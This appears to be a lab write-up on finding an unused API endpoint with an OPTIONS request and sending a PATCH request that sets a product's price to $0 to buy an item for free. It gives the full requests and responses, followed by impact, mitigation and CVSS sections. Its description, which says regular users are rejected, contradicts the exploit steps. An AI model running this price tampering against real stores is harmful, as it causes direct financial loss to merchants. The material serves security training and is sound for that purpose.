# Title: Finding and Exploiting an Unused API Endpoint

# **Description**

The application exposes a `PATCH /api/products/{id}/price` endpoint that is not surfaced in the UI but exists in the API layer. While the endpoint rejects requests from regular users, it fails to validate the range or reasonableness of the `price` value it accepts.

The discovery process relies on **HTTP method enumeration**: sending an `OPTIONS` request to an observed API path causes the server to return an `Allow` header listing all methods the endpoint supports. This reveals `PATCH` as a valid method even if the UI never uses it.

The exploitation relies on **missing server-side business logic validation**: once a valid `PATCH` request is sent with the correct `Content-Type`, the API accepts any integer as a price — including `0`. The application trusts the API-supplied value and completes the checkout at the manipulated price.

Discovery and exploitation chain:

```
GET /api/products/1/price         → reveals current price schema
OPTIONS /api/products/1/price     → returns Allow: GET, POST, PATCH
PATCH /api/products/1/price       → {"price": 0}  → price set to $0.00
Add to cart → checkout            → Leather Jacket purchased for $0.00
```

# **Steps to Exploit**

1. Browse the application and observe product API calls in Burp HTTP history (e.g., `GET /api/products/1/price`).
2. Send this request to Repeater. Change the method to `OPTIONS` and send. Read the `Allow` response header — it includes `PATCH`.
3. Change the method to `GET` to observe the current price JSON structure and confirm the field name is `price`.
4. Change the method to `PATCH`. Set `Content-Type: application/json` and send the body: `{"price": 0}`.
5. The server accepts the request and updates the product price to `$0.00`.
6. Add the Leather Jacket to your cart and complete checkout at $0.00.

# **Proof of Concept**

**Step 1 — Method discovery:**

```
OPTIONS /api/products/1/price HTTP/2
Host: YOUR-LAB-ID.web-security-academy.net
```

**Response:**

```
HTTP/2 200 OK
Allow: GET, POST, PATCH
```

**Step 2 — Price manipulation:**

```
PATCH /api/products/1/price HTTP/2
Host: YOUR-LAB-ID.web-security-academy.net
Cookie: session=YOUR_SESSION_COOKIE
Content-Type: application/json

{"price": 0}
```

**Response:**

```
HTTP/2 200 OK
{"price": 0, "message": "Price updated"}
```

**Step 3 — Checkout at $0.00:**  
Add the item to cart → proceed to checkout → order confirmed for $0.00.

**Screenshot – `PATCH` request setting the Leather Jacket price to $0 in Burp Repeater:**

![PATCH request with price 0](<images/Finding and exploiting an unused API endpoint.png>)

# **Impact**

- Any authenticated user can set the price of any product to an arbitrary value including $0.
- Direct financial loss to the merchant — high-value items purchasable for free.
- If the `price` parameter accepts negative values, cart totals could be driven negative, potentially triggering refunds.
- Unused or undocumented API endpoints bypass the UI-level business rules that would normally prevent price manipulation.
- Other PATCH-able fields (quantity limits, stock levels, discount codes) may be equally unvalidated.

# **Mitigation / Remediation**

1. Enforce **server-side business logic validation** on all API inputs: price must be a positive integer above a minimum threshold; reject values of 0 or below.
2. Apply **role-based authorization** to the `PATCH` endpoint — only admin or inventory roles should be permitted to modify product prices.
3. Do not expose price modification endpoints to the same API surface used by end-user clients. Use a separate, authenticated internal API or admin interface for inventory management.
4. Disable or remove API endpoints that are not actively used by the production application. Unused endpoints should not be reachable from the public internet.
5. Log and alert on all `PATCH`/`PUT` requests to product price fields, treating them as privileged operations requiring audit trails.

# **CVSS Score**

CVSS v3.1 Score: **6.5 (Medium)**
Vector: `CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:N/I:H/A:N`

# **CVSS Justification**

| Metric | Value | Reasoning |
|---|---|---|
| Attack Vector | Network | Exploitable via standard HTTP requests |
| Attack Complexity | Low | Method enumeration with `OPTIONS` is trivial; payload is a simple JSON body |
| Privileges Required | Low | Requires a registered user account to obtain a valid session cookie |
| User Interaction | None | Entirely attacker-driven |
| Scope | Unchanged | Impact limited to product pricing data within the application |
| Confidentiality | None | No data exfiltrated |
| Integrity | High | Product prices can be arbitrarily modified, causing financial damage |
| Availability | None | No service disruption |
